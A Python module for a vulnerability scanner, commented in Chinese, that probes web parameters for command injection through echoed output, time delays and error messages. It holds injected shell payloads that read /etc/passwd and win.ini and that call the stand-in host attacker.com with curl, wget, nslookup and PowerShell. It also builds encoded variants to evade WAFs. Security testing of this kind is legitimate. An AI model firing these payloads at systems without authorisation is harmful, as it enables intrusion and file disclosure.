"""
命令注入增强检测 POC
覆盖更多命令注入场景：盲注、时间延迟、带外检测等
"""
import urllib.parse
import time
from modules.poc.base import BasePOC, ScanResult


class CMDInjectionAdvancedPOC(BasePOC):
    tags = ["cmdi", "rce"]
    """命令注入增强检测 (覆盖更多场景)"""

    name = "命令注入(增强)"
    poc_id = "CMDIAdvanced"  # 覆盖自动发现的键名
    severity = "高危"
    description = "检测目标是否存在命令注入漏洞 (增强版，覆盖盲注和时间延迟)"

    # 时间延迟 Payloads (用于盲注检测)
    TIME_DELAY_PAYLOADS = [
        ("; sleep 5", 5, "Unix sleep"),
        ("| sleep 5", 5, "Unix pipe sleep"),
        ("& sleep 5", 5, "Unix background sleep"),
        ("`sleep 5`", 5, "Unix backtick sleep"),
        ("$(sleep 5)", 5, "Unix $() sleep"),
        ("; ping -n 5 127.0.0.1", 5, "Windows ping delay"),
        ("| ping -n 5 127.0.0.1", 5, "Windows pipe ping"),
        ("& ping -n 5 127.0.0.1", 5, "Windows background ping"),
        ("; timeout 5", 5, "Windows timeout"),
    ]

    # DNS 带外检测 (Blind OOB)
    OOB_PAYLOADS = [
        ("; nslookup attacker.com", "nslookup", "DNS OOB Unix"),
        ("| nslookup attacker.com", "nslookup", "DNS OOB Unix pipe"),
        ("& nslookup attacker.com", "nslookup", "DNS OOB Unix bg"),
        ("; dig attacker.com", "dig", "DNS OOB Dig"),
        ("; curl http://attacker.com/x", "curl", "HTTP OOB curl"),
        ("| wget http://attacker.com/x", "wget", "HTTP OOB wget"),
        ("& powershell -c Invoke-WebRequest http://attacker.com/x", "Invoke-WebRequest", "HTTP OOB PS"),
    ]

    # 响应内容关键字注入
    RESPONSE_PAYLOADS = [
        ("; echo INJECTION_TEST_12345", "INJECTION_TEST_12345", "Echo 注入"),
        ("| echo INJECTION_TEST_12345", "INJECTION_TEST_12345", "Pipe Echo 注入"),
        ("& echo INJECTION_TEST_12345", "INJECTION_TEST_12345", "Background Echo 注入"),
        ("; whoami", "", "whoami 注入"),
        ("| id", "", "id 注入 (Unix)"),
        ("& type C:\\Windows\\win.ini", "windows", "Windows 文件读取"),
        ("; cat /etc/passwd", "root:", "Unix 文件读取"),
    ]

    # 常见命令注入参数
    PARAMS = [
        "cmd", "command", "exec", "execute", "ping", "nslookup",
        "query", "input", "host", "ip", "address", "url", "path",
        "file", "id", "name", "search", "keyword", "q", "term"
    ]

    async def check(self):
        """检测命令注入 (增强版)"""
        # 获取基线响应时间
        start = time.time()
        base_resp = await self.http.get(self.target.url)
        base_time = time.time() - start
        base_text = base_resp.get("text", "") if base_resp else ""

        # WAF 检测 → 生成 Ghost Bits 编码变体
        _ghost_response = []
        _ghost_time = []
        if self.http.waf_detected:
            for payload, indicator, desc in self.RESPONSE_PAYLOADS:
                try:
                    for variant in self.encode_payload(payload):
                        _ghost_response.append((variant, indicator, f"Ghost Bits {desc}"))
                except Exception:
                    pass
            for payload, delay, desc in self.TIME_DELAY_PAYLOADS:
                try:
                    for variant in self.encode_payload(payload):
                        _ghost_time.append((variant, delay, f"Ghost Bits {desc}"))
                except Exception:
                    pass
        all_response_payloads = list(self.RESPONSE_PAYLOADS) + _ghost_response
        all_time_payloads = list(self.TIME_DELAY_PAYLOADS) + _ghost_time

        # 检测方式1: 响应内容注入
        for param in self.PARAMS:
            for payload, indicator, desc in all_response_payloads:
                if not payload:
                    continue
                encoded = urllib.parse.quote(payload)
                test_url = f"{self.target.url}?{param}={encoded}"
                resp = await self.http.get(test_url)
                if not resp:
                    continue
                text = resp.get("text", "")

                # 检查注入的命令结果是否出现在响应中
                if indicator and indicator in text and indicator not in base_text:
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描", name=self.name, severity=self.severity,
                        target=test_url,
                        detail=f"参数 {param} 存在命令注入漏洞 ({desc})",
                        evidence=f"Payload: {payload}\n"
                                 f"响应包含命令执行结果特征: {indicator}",
                        solution="永远不要将用户输入直接拼接到系统命令中；"
                                 "使用白名单校验输入；使用安全的 API 替代系统命令；"
                                 "实施严格的输入验证和输出编码"
                    ))
                    return True

        # 检测方式2: 时间延迟 (盲注)
        for param in ["ip", "host", "ping", "command"]:
            for payload, delay, desc in all_time_payloads:
                encoded = urllib.parse.quote(payload)
                test_url = f"{self.target.url}?{param}={encoded}"
                start = time.time()
                resp = await self.http.get(test_url, timeout=delay + 5)
                elapsed = time.time() - start

                # 响应时间明显增加
                if elapsed >= delay * 0.8 and elapsed > base_time + 3:
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描", name=self.name, severity=self.severity,
                        target=test_url,
                        detail=f"参数 {param} 可能存在盲注命令注入 ({desc})",
                        evidence=f"Payload: {payload}\n"
                                 f"基线响应时间: {base_time:.2f}s\n"
                                 f"注入后响应时间: {elapsed:.2f}s\n"
                                 f"预期延迟: {delay}s",
                        solution="使用安全的 API 替代系统命令；"
                                 "实施严格的输入验证；对所有用户输入进行白名单校验"
                    ))
                    return True

        # 检测方式3: 通过常见错误响应判断
        error_payloads = [
            "; invalid_command_xyz",
            "| invalid_command_xyz",
            "& invalid_command_xyz",
        ]
        error_keywords = [
            "command not found", "not recognized", "syntax error",
            "is not a valid", "unknown command", "错误的命令"
        ]
        for param in self.PARAMS[:5]:
            for payload in error_payloads:
                encoded = urllib.parse.quote(payload)
                test_url = f"{self.target.url}?{param}={encoded}"
                resp = await self.http.get(test_url)
                if not resp:
                    continue
                text = resp.get("text", "").lower()
                for kw in error_keywords:
                    if kw in text and kw not in base_text.lower():
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描", name=self.name, severity=self.severity,
                            target=test_url,
                            detail=f"参数 {param} 可能存在命令注入 (错误信息泄露)",
                            evidence=f"Payload: {payload}\n"
                                     f"响应包含命令错误信息: {kw}",
                            solution="禁止将用户输入拼接到系统命令；"
                                     "配置自定义错误处理，避免泄露系统信息"
                        ))
                        return True

        return None